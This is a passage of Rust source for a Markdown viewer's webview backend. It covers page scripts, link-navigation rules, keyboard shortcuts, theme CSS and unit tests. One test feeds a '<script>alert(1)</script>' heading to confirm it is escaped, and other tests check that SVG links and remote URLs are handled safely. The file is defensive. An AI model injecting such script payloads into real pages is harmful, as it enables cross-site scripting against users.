        for (var i = textNodes.length - 1; i >= 0; i--) {{
            var node = textNodes[i];
            var text = node.textContent;
            var textLower = text.toLowerCase();
            var idx = textLower.lastIndexOf(queryLower);
            while (idx >= 0) {{
                var range = document.createRange();
                range.setStart(node, idx);
                range.setEnd(node, idx + query.length);
                var mark = document.createElement('mark');
                mark.className = 'search-highlight';
                range.surroundContents(mark);
                node = mark.previousSibling || node.parentNode.firstChild;
                idx = idx > 0 ? node.textContent.toLowerCase().lastIndexOf(queryLower, idx - 1) : -1;
            }}
        }}
        matches = document.querySelectorAll('mark.search-highlight');
        if (matches.length > 0) {{ currentIdx = 0; goToCurrent(); }}
        updateInfo();
    }}

    function goToCurrent() {{
        document.querySelectorAll('mark.search-highlight.current').forEach(function(m) {{ m.classList.remove('current'); }});
        if (matches.length > 0 && currentIdx >= 0) {{
            matches[currentIdx].classList.add('current');
            matches[currentIdx].scrollIntoView({{ behavior: 'smooth', block: 'center' }});
        }}
    }}

    function updateInfo() {{
        var info = document.getElementById('searchInfo');
        if (matches.length === 0) {{ info.textContent = '0/0'; }}
        else {{ info.textContent = (currentIdx + 1) + '/' + matches.length; }}
    }}

    window.searchNav = function(dir) {{
        if (matches.length === 0) return;
        currentIdx = (currentIdx + dir + matches.length) % matches.length;
        goToCurrent();
        updateInfo();
    }};

    window.closeSearch = function() {{
        document.getElementById('searchBar').style.display = 'none';
        clearHighlights();
        updateInfo();
    }};

    // Ctrl/Cmd+F and Escape are handled by the central shortcut dispatcher.
    document.addEventListener('keydown', function(e) {{
        if (e.key === 'Enter' && document.activeElement === document.getElementById('searchInput')) {{
            e.preventDefault();
            if (e.shiftKey) {{ window.searchNav(-1); }}
            else {{ window.searchNav(1); }}
        }}
    }});

    document.getElementById('searchInput').addEventListener('input', function() {{
        highlightMatches(this.value);
    }});
}})();
</script>
{highlight_script}
{mermaid_script}
<div id="expand-overlay"><div id="expand-content"></div></div>
<script>
(function() {{
    var ICON = '<svg width="14" height="14" viewBox="0 0 14 14" fill="white"><path d="M0 0v4h1.5V1.5H4V0H0zm10 0v1.5h2.5V4H14V0h-4zm0 14h4v-4h-1.5v2.5H10V14zM0 10v4h4v-1.5H1.5V10H0z"/></svg>';
    var overlay = document.getElementById('expand-overlay');
    var content = document.getElementById('expand-content');

    function open(el) {{
        content.innerHTML = '';
        content.appendChild(el.cloneNode(true));
        overlay.style.display = 'flex';
    }}

    function wrap(el) {{
        if (el.closest('.expandable') || el.closest('#expand-overlay')) return;
        var w = document.createElement('div');
        w.className = 'expandable';
        el.parentNode.insertBefore(w, el);
        w.appendChild(el);
        var btn = document.createElement('button');
        btn.className = 'expand-btn';
        btn.title = 'View fullscreen';
        btn.innerHTML = ICON;
        w.appendChild(btn);
    }}

    // Every code block gets a copy button, as the `gui` backend has.
    function addCopyButtons() {{
        var blocks = document.querySelectorAll('.content pre');
        for (var i = 0; i < blocks.length; i++) {{
            var pre = blocks[i];
            if (pre.parentNode && pre.parentNode.className === 'code-wrap') continue;
            var w = document.createElement('div');
            w.className = 'code-wrap';
            pre.parentNode.insertBefore(w, pre);
            w.appendChild(pre);
            var btn = document.createElement('button');
            btn.className = 'copy-btn';
            btn.type = 'button';
            btn.textContent = 'Copy';
            w.appendChild(btn);
        }}
    }}
    addCopyButtons();
    // The document is replaced on reload, so the buttons are put back then too.
    window.addCopyButtons = addCopyButtons;

    document.addEventListener('click', function(e) {{
        var copy = e.target.closest('.copy-btn');
        if (!copy) return;
        e.stopPropagation(); e.preventDefault();
        var pre = copy.closest('.code-wrap').querySelector('pre');
        if (!pre) return;
        var text = pre.innerText;
        var say = function(word) {{
            copy.textContent = word;
            setTimeout(function() {{ copy.textContent = 'Copy'; }}, 1200);
        }};
        var done = function() {{ say('Copied'); }};
        var failed = function() {{ say('Failed'); }};
        if (navigator.clipboard && navigator.clipboard.writeText) {{
            navigator.clipboard.writeText(text).then(done, failed);
            return;
        }}
        // Older WebKitGTK has no async clipboard: fall back to a selection.
        var area = document.createElement('textarea');
        area.value = text;
        area.setAttribute('readonly', '');
        area.style.position = 'absolute';
        area.style.left = '-9999px';
        document.body.appendChild(area);
        area.select();
        try {{
            // `execCommand` reports a refusal by returning false rather than by
            // throwing, so saying "Copied" on anything but true would be a lie.
            if (document.execCommand('copy')) {{ done(); }} else {{ failed(); }}
        }} catch (err) {{
            failed();
        }} finally {{
            // Even after an exception: otherwise the textarea stays in the page.
            document.body.removeChild(area);
        }}
    }});

    // Delegated listeners — avoids per-element addEventListener issues in WebKitGTK
    document.addEventListener('click', function(e) {{
        var btn = e.target.closest('.expand-btn');
        if (!btn) return;
        e.stopPropagation(); e.preventDefault();
        var el = btn.closest('.expandable').querySelector('img, svg');
        if (el) open(el);
    }});
    document.addEventListener('dblclick', function(e) {{
        var el = e.target.closest('.content img, .content svg');
        if (el) {{ e.stopPropagation(); e.preventDefault(); open(el); }}
    }});

    // Any click closes it: the enlarged image is sized to 95% of the viewport
    // whatever its aspect ratio, so most of what looks like backdrop is in
    // fact `#expand-content`, and a click there must close it too.
    overlay.addEventListener('click', function() {{ overlay.style.display = 'none'; }});
    document.addEventListener('keydown', function(e) {{
        if (e.key === 'Escape') overlay.style.display = 'none';
    }});

    new MutationObserver(function(ms) {{
        ms.forEach(function(m) {{
            m.addedNodes.forEach(function(n) {{
                if (!n.tagName) return;
                var t = n.tagName.toUpperCase();
                if (t === 'SVG' || t === 'IMG') wrap(n);
                else if (n.querySelectorAll) n.querySelectorAll('svg,img').forEach(wrap);
            }});
        }});
    }}).observe(document.querySelector('.content'), {{ childList: true, subtree: true }});

    document.readyState === 'loading'
        ? document.addEventListener('DOMContentLoaded', function() {{ document.querySelectorAll('.content img, .content svg').forEach(wrap); }})
        : document.querySelectorAll('.content img, .content svg').forEach(wrap);
}})();
</script>
{shortcuts_help}
<script>{keyboard_script}</script>
</body>
</html>"#,
        css = github_css(),
        toc = toc_html,
        body = body,
        highlight_script = highlight_script,
        mermaid_script = mermaid_script,
        theme_overrides = theme_overrides,
        shortcuts_help = build_shortcuts_help_html(),
        keyboard_script = keyboard_script()
    )
}

// --- Navigation -----------------------------------------------------------

/// What the window should do when the page asks to navigate to a URL.
#[derive(Debug, PartialEq, Eq)]
enum NavDecision {
    /// The document mdr injected itself: let it load.
    Allow,
    /// A same-page `#anchor`: scroll, do not navigate.
    Anchor(String),
    /// Hand the URL to the system browser and keep the document on screen.
    OpenExternally(String),
    /// Another local Markdown file: load it in this window.
    OpenDocument(PathBuf),
    /// Anything else — refused, so the document can never be replaced by a
    /// remote page the user cannot navigate back from.
    Block,
}

/// URLs that identify the page mdr loaded itself.
///
/// `with_html()` hands the HTML straight to the engine, which reports the
/// document as `about:blank` on every platform wry supports (`loadHTMLString`
/// with a nil base URL on macOS, `load_html` on `WebKitGTK`, `NavigateToString`
/// on `WebView2`).
fn is_mdr_document_url(url: &str) -> bool {
    let lower = url.trim().to_ascii_lowercase();
    lower.is_empty() || lower == "about:blank" || lower == "about:srcdoc" || lower == "about:"
}

fn has_scheme(url: &str) -> bool {
    match url.find(':') {
        None => false,
        Some(idx) => {
            let scheme = &url[..idx];
            !scheme.is_empty()
                && scheme.starts_with(|c: char| c.is_ascii_alphabetic())
                && scheme
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'))
                // `foo/bar:baz` is a relative path, not a scheme.
                && !url[..idx].contains(['/', '?', '#'])
        }
    }
}

fn is_markdown_path(path: &Path) -> bool {
    path.extension()
        .and_then(|e| e.to_str())
        .is_some_and(|e| e.eq_ignore_ascii_case("md") || e.eq_ignore_ascii_case("markdown"))
}

/// Decide what to do with a navigation request, given the document on screen.
///
/// Pure on purpose: the effects (spawning a browser, swapping the document)
/// live in the caller so this can be tested without a window.
fn navigation_decision(url: &str, current_doc: &Path) -> NavDecision {
    let url = url.trim();

    // `#anchor`, possibly already resolved against the `about:blank` base URL.
    if let Some((base, fragment)) = url.split_once('#')
        && !fragment.is_empty()
        && is_mdr_document_url(base)
    {
        return NavDecision::Anchor(fragment.to_string());
    }
    if is_mdr_document_url(url) {
        return NavDecision::Allow;
    }

    let lower = url.to_ascii_lowercase();

    if lower.starts_with("http://") || lower.starts_with("https://") || lower.starts_with("mailto:")
    {
        return NavDecision::OpenExternally(url.to_string());
    }

    if lower.starts_with("file://") {
        let rest = &url["file://".len()..];
        // `file://localhost/x` is the same as `file:///x`.
        let rest = rest.strip_prefix("localhost").unwrap_or(rest);
        let path = PathBuf::from(percent_decode(
            rest.split(['?', '#']).next().unwrap_or(rest),
        ));
        return if is_markdown_path(&path) {
            NavDecision::OpenDocument(path)
        } else {
            NavDecision::Block
        };
    }

    // A relative link, if the engine hands one over unresolved.
    if !has_scheme(url) && !url.is_empty() {
        let target = percent_decode(url.split(['?', '#']).next().unwrap_or(url));
        let path = current_doc
            .parent()
            .unwrap_or_else(|| Path::new("."))
            .join(&target);
        if is_markdown_path(&path) {
            return NavDecision::OpenDocument(path);
        }
    }

    NavDecision::Block
}

/// Open a URL with the system browser.
///
/// No crate is pulled in for this: the platform opener is spawned directly.
/// `Command` passes the URL as a single argument without a shell, so nothing in
/// it can be interpreted — with the caveat that on Windows the URL travels
/// through `cmd.exe`, whose own quoting rules are looser; only `http(s)` and
/// `mailto` URLs, which [`navigation_decision`] alone produces, get here.
fn open_in_system_browser(url: &str) {
    use std::process::Command;

    vlog!("opening in the system browser: {}", url);
    let spawned = if cfg!(target_os = "macos") {
        Command::new("open").arg(url).spawn()
    } else if cfg!(target_os = "windows") {
        Command::new("cmd")
            .args(["/c", "start", ""])
            .arg(url)
            .spawn()
    } else {
        Command::new("xdg-open").arg(url).spawn()
    };
    if let Err(e) = spawned {
        vlog!("could not open {}: {}", url, e);
    }
}

// --- Keyboard shortcuts ---------------------------------------------------

/// IPC message the page sends when the user asks to close the window.
/// JavaScript cannot close a wry window on its own, so the request has to
/// travel back to the tao event loop.
const IPC_QUIT: &str = "mdr:quit";

/// Whether an IPC message from the page is a request to close the window.
/// Matched exactly: the page renders untrusted Markdown, so anything but the
/// literal request is ignored.
fn is_quit_request(message: &str) -> bool {
    message == IPC_QUIT
}

/// A keyboard shortcut of the webview backend.
///
/// `bindings` holds canonical tokens matched against the DOM key event:
/// an optional `mod+` prefix (Ctrl on Linux/Windows, Cmd on macOS) followed by
/// either a single character (case-sensitive, so `g` and `G` differ) or a
/// lowercased DOM key name such as `arrowdown`.
struct Shortcut {
    bindings: &'static [&'static str],
    action: &'static str,
    label: &'static str,
    description: &'static str,
    /// Whether the shortcut still fires while the caret is in the search field.
    /// Bare keys must not, or they would be swallowed instead of typed.
    fires_while_typing: bool,
}

const SHORTCUTS: &[Shortcut] = &[
    Shortcut {
        bindings: &["mod+q", "mod+w"],
        action: "quit",
        label: "Ctrl/Cmd + Q",
        description: "Close the window",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["mod+f"],
        action: "openSearch",
        label: "Ctrl/Cmd + F",
        description: "Search in the document",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["n"],
        action: "searchNext",
        label: "n",
        description: "Next search match",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["N"],
        action: "searchPrev",
        label: "N",
        description: "Previous search match",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["escape"],
        action: "closeOverlays",
        label: "Esc",
        description: "Close search, help or the expanded image",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["j", "arrowdown"],
        action: "scrollDown",
        label: "j / Down",
        description: "Scroll down",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["k", "arrowup"],
        action: "scrollUp",
        label: "k / Up",
        description: "Scroll up",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &[" ", "pagedown"],
        action: "pageDown",
        label: "Space / PgDn",
        description: "Page down",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["pageup"],
        action: "pageUp",
        label: "PgUp",
        description: "Page up",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["g", "home"],
        action: "goTop",
        label: "g / Home",
        description: "Go to the top of the document",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["G", "end"],
        action: "goBottom",
        label: "G / End",
        description: "Go to the bottom of the document",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["mod++", "mod+="],
        action: "zoomIn",
        label: "Ctrl/Cmd + +",
        description: "Zoom in",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["mod+-"],
        action: "zoomOut",
        label: "Ctrl/Cmd + -",
        description: "Zoom out",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["mod+0"],
        action: "zoomReset",
        label: "Ctrl/Cmd + 0",
        description: "Reset zoom",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["mod+b"],
        action: "toggleToc",
        label: "Ctrl/Cmd + B",
        description: "Show or hide the table of contents",
        fires_while_typing: true,
    },
    Shortcut {
        // A bare key, not `mod+d`: Ghostty, iTerm2 and Terminal.app all bind
        // Cmd+D and Cmd+Shift+D to splitting a pane, and a reader coming from
        // one reaches for that combination expecting a split. `t` is free in
        // all three backends, which is why it was picked.
        bindings: &["t"],
        action: "toggleTheme",
        label: "t",
        description: "Switch between the light and dark theme",
        fires_while_typing: false,
    },
    Shortcut {
        bindings: &["mod+p"],
        action: "print",
        label: "Ctrl/Cmd + P",
        description: "Print or export to PDF",
        fires_while_typing: true,
    },
    Shortcut {
        bindings: &["?"],
        action: "toggleHelp",
        label: "?",
        description: "Show or hide this shortcut list",
        fires_while_typing: false,
    },
];

/// Minimal HTML escaping for text interpolated into the generated page.
fn escape_html(text: &str) -> String {
    text.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
}

/// The shortcut table shown by the `?` overlay, built from [`SHORTCUTS`] so the
/// documentation can never drift from the actual bindings.
fn build_shortcuts_help_html() -> String {
    let mut rows = String::new();
    for sc in SHORTCUTS {
        rows.push_str(&format!(
            "<tr><td><kbd>{}</kbd></td><td>{}</td></tr>",
            escape_html(sc.label),
            escape_html(sc.description)
        ));
    }
    format!(
        r#"<div id="shortcuts-overlay"><div id="shortcuts-panel"><h2>Keyboard shortcuts</h2><table>{rows}</table></div></div>"#
    )
}

/// The binding table handed to the page, so the JS dispatcher and the help
/// overlay share a single source of truth.
fn bindings_json() -> String {
    let entries: Vec<serde_json::Value> = SHORTCUTS
        .iter()
        .map(|sc| {
            serde_json::json!({
                "action": sc.action,
                "bindings": sc.bindings,
                "firesWhileTyping": sc.fires_while_typing,
            })
        })
        .collect();
    serde_json::to_string(&entries).unwrap_or_else(|_| "[]".to_string())
}

const KEYBOARD_JS: &str = r"
(function() {
    var BINDINGS = __MDR_BINDINGS__;
    var byToken = {};
    BINDINGS.forEach(function(entry) {
        entry.bindings.forEach(function(token) { byToken[token] = entry; });
    });

    var ZOOM_STEPS = [70, 80, 90, 100, 110, 125, 150, 175, 200];
    var DEFAULT_ZOOM = 3;
    var zoomIdx = DEFAULT_ZOOM;
    function applyZoom() {
        document.documentElement.style.fontSize = (16 * ZOOM_STEPS[zoomIdx] / 100) + 'px';
    }

    function el(id) { return document.getElementById(id); }
    function isVisible(node) { return node && node.style.display !== 'none' && node.style.display !== ''; }
    // `.content` lays out with `overflow: visible`, so the page scrolls as a
    // whole: `document.scrollingElement` is the node that moves, and `window`
    // is the API that moves it.
    function scroller() {
        return document.scrollingElement || document.documentElement;
    }
    function systemTheme() {
        return (window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches) ? 'dark' : 'light';
    }

    function closeOverlays() {
        var help = el('shortcuts-overlay');
        if (isVisible(help)) { help.style.display = 'none'; return; }
        var expanded = el('expand-overlay');
        if (isVisible(expanded)) { expanded.style.display = 'none'; return; }
        if (window.closeSearch) window.closeSearch();
    }

    window.mdrActions = {
        quit: function() {
            if (window.ipc && window.ipc.postMessage) window.ipc.postMessage('__MDR_IPC_QUIT__');
        },
        openSearch: function() {
            var bar = el('searchBar');
            if (!bar) return;
            bar.style.display = 'flex';
            var input = el('searchInput');
            if (input) { input.focus(); input.select(); }
        },
        searchNext: function() { if (window.searchNav) window.searchNav(1); },
        searchPrev: function() { if (window.searchNav) window.searchNav(-1); },
        closeOverlays: closeOverlays,
        scrollDown: function() { window.scrollBy(0, 80); },
        scrollUp: function() { window.scrollBy(0, -80); },
        pageDown: function() { window.scrollBy(0, window.innerHeight * 0.9); },
        pageUp: function() { window.scrollBy(0, -window.innerHeight * 0.9); },
        goTop: function() { window.scrollTo(0, 0); },
        goBottom: function() { window.scrollTo(0, scroller().scrollHeight); },
        zoomIn: function() { if (zoomIdx < ZOOM_STEPS.length - 1) { zoomIdx++; applyZoom(); } },
        zoomOut: function() { if (zoomIdx > 0) { zoomIdx--; applyZoom(); } },
        zoomReset: function() { zoomIdx = DEFAULT_ZOOM; applyZoom(); },
        toggleToc: function() { document.body.classList.toggle('toc-hidden'); },
        toggleTheme: function() {
            var root = document.documentElement;
            var current = root.getAttribute('data-theme') || systemTheme();
            root.setAttribute('data-theme', current === 'dark' ? 'light' : 'dark');
        },
        print: function() { window.print(); },
        toggleHelp: function() {
            var help = el('shortcuts-overlay');
            if (!help) return;
            help.style.display = isVisible(help) ? 'none' : 'flex';
        }
    };

    function tokenFor(e) {
        if (!e.key) return '';
        var key = (e.key.length === 1) ? e.key : e.key.toLowerCase();
        return ((e.ctrlKey || e.metaKey) ? 'mod+' : '') + key;
    }

    function isTyping() {
        var node = document.activeElement;
        if (!node) return false;
        return node.tagName === 'INPUT' || node.tagName === 'TEXTAREA' || node.isContentEditable;
    }

    document.addEventListener('keydown', function(e) {
        var entry = byToken[tokenFor(e)];
        if (!entry) return;
        if (!entry.firesWhileTyping && isTyping()) return;
        var action = window.mdrActions[entry.action];
        if (!action) return;
        e.preventDefault();
        action(e);
    });

    var help = el('shortcuts-overlay');
    if (help) {
        help.addEventListener('click', function(e) {
            if (e.target === help) help.style.display = 'none';
        });
    }
})();
";

/// The keyboard layer of the generated page: the binding table plus its dispatcher.
fn keyboard_script() -> String {
    KEYBOARD_JS
        .replace("__MDR_BINDINGS__", &bindings_json())
        .replace("__MDR_IPC_QUIT__", IPC_QUIT)
}

// --- Theme toggle ---------------------------------------------------------

/// Re-emit the `prefers-color-scheme` rules of `css` under an explicit
/// `html[data-theme="..."]` scope, so the theme can also be switched by hand.
/// Rules behind any other media query are left out.
fn theme_override_css(css: &str) -> String {
    let mut out = String::new();
    let mut cursor = 0;
    while let Some(offset) = css[cursor..].find("@media") {
        let at = cursor + offset;
        let Some(open_offset) = css[at..].find('{') else {
            break;
        };
        let open = at + open_offset;
        let prelude = &css[at..open];

        let mut depth = 0usize;
        let mut close = None;
        for (idx, ch) in css[open..].char_indices() {
            match ch {
                '{' => depth += 1,
                '}' => {
                    depth -= 1;
                    if depth == 0 {
                        close = Some(open + idx);
                        break;
                    }
                }
                _ => {}
            }
        }
        let Some(close) = close else {
            break;
        };

        if prelude.contains("prefers-color-scheme") {
            let theme = if prelude.contains("dark") {
                Some("dark")
            } else if prelude.contains("light") {
                Some("light")
            } else {
                None
            };
            if let Some(theme) = theme {
                out.push_str(&scope_rules_to_theme(&css[open + 1..close], theme));
            }
        }
        cursor = close + 1;
    }
    out
}

/// Prefix every selector of `rules` with the themed root selector.
/// `:root` is replaced rather than nested, since it *is* the themed element.
fn scope_rules_to_theme(rules: &str, theme: &str) -> String {
    let scope = format!(r#"html[data-theme="{theme}"]"#);
    let mut out = String::new();
    let mut rest = rules;
    while let Some(open) = rest.find('{') {
        let Some(close_offset) = rest[open..].find('}') else {
            break;
        };
        let close = open + close_offset;
        let selectors = rest[..open].trim();
        if !selectors.is_empty() {
            let scoped: Vec<String> = selectors
                .split(',')
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(|s| match s.strip_prefix(":root") {
                    Some(tail) => format!("{scope}{tail}"),
                    None => format!("{scope} {s}"),
                })
                .collect();
            out.push_str(&scoped.join(","));
            out.push_str(" {");
            out.push_str(&rest[open + 1..close]);
            out.push_str("}\n");
        }
        rest = &rest[close + 1..];
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn toc_twisty_only_on_headings_with_subheadings() {
        let entry = |level, text: &str| toc::TocEntry {
            level,
            text: text.to_string(),
            anchor: text.to_lowercase(),
        };
        // A has B under it, C has D; B, D and E have nothing deeper after them.
        let html = build_toc_html(&[
            entry(1, "A"),
            entry(2, "B"),
            entry(2, "C"),
            entry(3, "D"),
            entry(1, "E"),
        ]);
        let items: Vec<&str> = html.split("</li>").filter(|s| !s.is_empty()).collect();
        let folds: Vec<bool> = items.iter().map(|li| li.contains("toc-twisty")).collect();
        assert_eq!(folds, [true, false, true, false, false]);
        assert!(items[3].starts_with(r#"<li class="toc-h3" data-level="3">"#));
    }

    #[test]
    fn toc_heading_text_is_escaped() {
        // The page allows inline scripts, so a heading that contains markup
        // must not reach the sidebar as markup.
        let html = build_toc_html(&[toc::TocEntry {
            level: 1,
            text: "x <script>alert(1)</script>".to_string(),
            anchor: "x".to_string(),
        }]);
        assert!(!html.contains("<script>"), "{html}");
        assert!(
            html.contains("<a href=\"#x\">x &lt;script&gt;alert(1)&lt;/script&gt;</a>"),
            "{html}"
        );
    }

    #[test]
    fn build_html_does_not_block_clipboard_in_csp() {
        let toc = vec![];
        let html = build_html("<p>Hello</p>", &toc);
        // CSP must NOT block clipboard API — it should either omit clipboard restrictions
        // or not have a restrictive default-src that prevents copy operations
        // The key is that the webview's native copy (Cmd+C/Ctrl+C) works through
        // the OS menu, not through CSP-gated JavaScript APIs
        assert!(
            html.contains("Content-Security-Policy"),
            "CSP should be present"
        );
        // Verify CSP doesn't block scripts (needed for search, mermaid, etc.)
        assert!(
            html.contains("script-src 'unsafe-inline'"),
            "Scripts must be allowed for search to work"
        );
    }

    // --- highlight.js / KDL highlighting tests ---

    #[test]
    fn highlight_js_injected_when_code_blocks_present() {
        let toc = vec![];
        let body = r#"<pre><code class="language-rust">fn main() {}</code></pre>"#;
        let html = build_html(body, &toc);
        assert!(
            html.contains("hljs.highlightAll()"),
            "hljs.highlightAll() must be present when code blocks exist"
        );
        assert!(
            html.contains("hljsDefineKdl"),
            "KDL language definition must be injected"
        );
        assert!(
            html.contains("hljs.registerLanguage('kdl'"),
            "KDL must be registered with highlight.js"
        );
    }

    #[test]
    fn highlight_js_not_injected_for_prose_only() {
        let toc = vec![];
        let html = build_html("<p>No code here</p>", &toc);
        assert!(
            !html.contains("hljs.highlightAll()"),
            "hljs should not be injected for prose-only content"
        );
        assert!(
            !html.contains("hljsDefineKdl"),
            "KDL grammar should not be injected for prose-only content"
        );
    }

    #[test]
    fn kdl_grammar_registers_correct_language_name() {
        // The grammar file must declare hljsDefineKdl and reference 'kdl' as the language name
        assert!(
            HIGHLIGHT_KDL.contains("hljsDefineKdl"),
            "Grammar must export hljsDefineKdl function"
        );
        assert!(
            HIGHLIGHT_KDL.contains("name: 'KDL'"),
            "Grammar must declare name: 'KDL'"
        );
        assert!(
            HIGHLIGHT_KDL.contains("aliases: ['kdl']"),
            "Grammar must include 'kdl' alias"
        );
    }

    #[test]
    fn kdl_grammar_covers_key_token_types() {
        // Verify the grammar handles all major KDL v2 token types
        assert!(
            HIGHLIGHT_KDL.contains("title.function"),
            "Node names need title.function scope"
        );
        assert!(
            HIGHLIGHT_KDL.contains("'attr'"),
            "Property keys need attr scope"
        );
        assert!(
            HIGHLIGHT_KDL.contains("'string'"),
            "Strings need string scope"
        );
        assert!(
            HIGHLIGHT_KDL.contains("'number'"),
            "Numbers need number scope"
        );
        assert!(
            HIGHLIGHT_KDL.contains("'literal'"),
            "Keyword literals need literal scope"
        );
        assert!(
            HIGHLIGHT_KDL.contains("'type'"),
            "Type annotations need type scope"
        );
        assert!(
            HIGHLIGHT_KDL.contains("'comment'"),
            "Comments need comment scope"
        );
    }

    #[test]
    fn kdl_grammar_handles_all_literals() {
        // #true #false #null #inf #-inf #nan must all be covered
        assert!(
            HIGHLIGHT_KDL.contains("#(?:true|false|null|nan|-inf|inf)")
                || (HIGHLIGHT_KDL.contains("true")
                    && HIGHLIGHT_KDL.contains("false")
                    && HIGHLIGHT_KDL.contains("null")
                    && HIGHLIGHT_KDL.contains("inf")),
            "Grammar must cover all KDL v2 keyword literals"
        );
    }

    #[test]
    fn kdl_grammar_handles_raw_strings() {
        // Raw strings #"..."# syntax must be present
        assert!(
            HIGHLIGHT_KDL.contains("#+\""),
            "Grammar must handle raw string start #\""
        );
        assert!(
            HIGHLIGHT_KDL.contains("\"#+"),
            "Grammar must handle raw string end \"#"
        );
    }

    #[test]
    fn kdl_grammar_handles_slashdash() {
        assert!(
            HIGHLIGHT_KDL.contains("/-"),
            "Grammar must handle slashdash comments"
        );
    }

    #[test]
    fn highlight_css_includes_both_themes() {
        assert!(
            HIGHLIGHT_CSS.contains("prefers-color-scheme:light"),
            "Must include light theme"
        );
        assert!(
            HIGHLIGHT_CSS.contains("prefers-color-scheme:dark"),
            "Must include dark theme"
        );
        // Both themes must define .hljs background
        assert!(
            HIGHLIGHT_CSS.contains("#fff"),
            "Light theme must set white background"
        );
        assert!(
            HIGHLIGHT_CSS.contains("#0d1117"),
            "Dark theme must set dark background"
        );
    }

    #[test]
    fn highlight_css_includes_kdl_overrides() {
        // Node names: bold red
        assert!(
            HIGHLIGHT_CSS.contains(".language-kdl .hljs-title"),
            "KDL node name override must be present"
        );
        assert!(
            HIGHLIGHT_CSS.contains("font-weight:bold"),
            "KDL node names must be bold"
        );
        // Property keys: italic
        assert!(
            HIGHLIGHT_CSS.contains(".language-kdl .hljs-attr"),
            "KDL property key override must be present"
        );
        assert!(
            HIGHLIGHT_CSS.contains("font-style:italic"),
            "KDL property keys must be italic"
        );
        // Attribute values: light blue
        assert!(
            HIGHLIGHT_CSS.contains(".language-kdl .hljs-string"),
            "KDL value override must be present"
        );
        // Dark mode overrides present
        assert!(
            HIGHLIGHT_CSS.contains(".language-kdl .hljs-title,.language-kdl .function_"),
            "Dark mode KDL node name override must be present"
        );
    }

    #[test]
    fn resolve_local_images_svg_rasterized_to_png() {
        let dir = std::env::temp_dir().join("mdr_test_webview_svg_raster");
        std::fs::create_dir_all(&dir).unwrap();

        let svg_content = r#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><rect width="100" height="100" fill="red"/></svg>"#;
        std::fs::write(dir.join("test.svg"), svg_content).unwrap();

        let html = r#"<img src="test.svg" alt="test">"#;
        let result = resolve_local_images(html, &dir);

        // SVG should be rasterized to PNG data URI (not inlined as raw SVG)
        assert!(
            result.contains("data:image/png;base64,"),
            "SVG should be rasterized to PNG, got: {result}"
        );
        assert!(
            !result.contains("<svg"),
            "Raw SVG should NOT be inlined (security), got: {result}"
        );
        assert!(
            result.contains("<img"),
            "Should remain an <img> tag with PNG data URI"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_svg_with_links_is_safe() {
        // SVGs with <a> tags must NOT be inlined (they cause navigation)
        let dir = std::env::temp_dir().join("mdr_test_webview_svg_links");
        std::fs::create_dir_all(&dir).unwrap();

        let svg_with_links = r#"<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
<a href="https://example.com"><rect width="100" height="100" fill="blue"/></a></svg>"#;
        std::fs::write(dir.join("logo.svg"), svg_with_links).unwrap();

        let html = r#"<img src="logo.svg" alt="logo">"#;
        let result = resolve_local_images(html, &dir);

        // Must NOT contain raw SVG with links
        assert!(
            !result.contains("href=\"https://example.com\""),
            "SVG links must not leak into page, got: {result}"
        );
        assert!(
            result.contains("data:image/png;base64,"),
            "Should be rasterized to safe PNG, got: {result}"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_non_svg_uses_data_uri() {
        let dir = std::env::temp_dir().join("mdr_test_webview_png_datauri");
        std::fs::create_dir_all(&dir).unwrap();

        let png_path = dir.join("test.png");
        let mut img = image::RgbaImage::new(1, 1);
        img.put_pixel(0, 0, image::Rgba([255, 0, 0, 255]));
        img.save(&png_path).unwrap();

        let html = r#"<img src="test.png" alt="pixel">"#;
        let result = resolve_local_images(html, &dir);

        assert!(
            result.contains("data:image/png;base64,"),
            "PNG should use data URI, got: {result}"
        );
        assert!(
            result.contains("<img"),
            "img tag should be preserved for PNG, got: {result}"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn resolve_local_images_preserves_remote_urls_when_they_cannot_be_fetched() {
        // Remote images are now inlined when they can be downloaded (#60), so
        // the guarantee this test protects is the fallback: when the download
        // does not happen, the tag must come out untouched rather than broken.
        // Offline mode plus a `.invalid` host (RFC 2606: never resolvable) make
        // sure no request leaves the machine, whatever the global offline flag
        // does in parallel tests.
        let dir = std::env::temp_dir();
        let html = r#"<img src="https://example.invalid/image.svg" alt="remote">"#;

        crate::core::set_offline(true);
        let result = resolve_local_images(html, &dir);
        crate::core::set_offline(false);

        assert_eq!(
            result, html,
            "An unreachable remote URL must be preserved unchanged"
        );
    }

    #[test]
    fn a_remote_url_is_unescaped_before_being_fetched() {
        assert_eq!(
            unescape_url_entities("https://img.shields.io/b.svg?a=1&amp;b=2"),
            "https://img.shields.io/b.svg?a=1&b=2"
        );
        assert_eq!(
            unescape_url_entities("https://example.com/a.png"),
            "https://example.com/a.png"
        );
    }

    #[test]
    fn remote_images_are_recognised_as_fetchable() {
        // The substitution path itself needs the network, so what is tested
        // here is the branch selection: an http(s) src goes to the fetcher
        // (which declines while offline) and never to the local-file resolver.
        assert!(crate::core::net::is_remote_url(
            "https://example.invalid/a.png"
        ));
        crate::core::set_offline(true);
        let inlined = crate::core::net::remote_image_data_uri("https://example.invalid/a.png");
        crate::core::set_offline(false);
